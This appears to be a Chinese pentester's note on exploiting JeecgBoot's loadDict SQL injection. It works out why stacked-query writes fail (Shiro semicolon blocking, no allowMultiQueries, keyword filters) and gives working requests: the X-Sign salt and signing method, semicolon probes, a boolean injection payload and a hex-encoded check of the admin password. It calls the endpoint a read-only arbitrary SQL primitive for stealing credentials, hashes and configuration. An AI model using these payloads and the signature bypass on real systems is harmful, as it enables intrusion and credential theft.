## 判据（出现任一条即可判「堆叠写库不可行」，三条同时命中则彻底封死）
1. URI **路径**里出现 `;` → 全站统一 HTTP 400（连不存在路径也 400；raw `;` 与 `%3B` 都拦；`?x=1;2` 放 query 则正常）。
   - 这是 Shiro `InvalidRequestFilter`（blockSemicolon 默认 true）在前置过滤，根本没到 Spring 路由。
   - `%u003B`（Tomcat 遗留编码）会被 nginx 直接 HTML 400。
2. 目标主数据源 JDBC URL 无 `allowMultiQueries=true`（MySQL Connector/J 默认 false）⇒ 即使分号进了 SQL，服务端也只会回 1064 语法错，第二条语句不会执行。
   - 用 Druid（若默认口令可登）/actuator/env/配置泄露读 URL；Druid 面板 datasource.json 需 `-H "Cookie: JSESSIONID=..."` 显式传（Cookie Path=/jeecg-boot 与 /jeecgbootdruid 不匹配）。
3. `keyword` query 参数确实被原样拼进同一 WHERE 的 LIKE 子句（报错会回显完整 SQL），但同一层 SQL 过滤拦 `;`，另有字符过滤拦引号（「搜索关键字存在非法字符」）；`condition` 段拦 select/等（「参数存在SQL注入风险」）。所以引号+分号的 breakout 也过不去。

## 复现要点（只读、零写）
- 无签名对照：`GET /jeecgboot/sys/dict/loadDict/sys_user,id,id.js` → 200 code:500「Sign签名校验失败」（证明 .js 已过 Shiro）。
- 带 X-Sign（盐 dd05f1c54d63749eda95f9fa6d49v442a，sign=MD5(JSON({"x-path-variable":<decoded dictCode>}))）可正常读。
- 分号探针：`GET /jeecgboot/sys/dict/loadDict/sys_user,id,id,1=1;qa` → 400；`%3B` 同。
- keyword 拼接回显：`GET .../loadDict/sys_user,username,username,1=1&&(@a.js:=1)&&@a.js?keyword=admin;x`（签名需把 keyword 一并纳入 JSON）→ code:500 回显 `... and (username like '%admin;x%' or ...)`。
- 收尾用布尔对照确认目标口令未被改动：`username=0x61646d696e&&password=0x<hex>` 命中 1 行 = 未变。

## 适用与限制
- 只针对「经 URI 路径传 payload + master 数据源」的 loadDict 堆叠写；若某实例把分号放 body/POST 且 datasource 开了 allowMultiQueries=true，仍可能成立，需按上述 2 单独确认。
- loadDict 仍是有效的**只读**任意 SQL 读取原语（读凭据/哈希/配置），不要因本条否定其读取价值。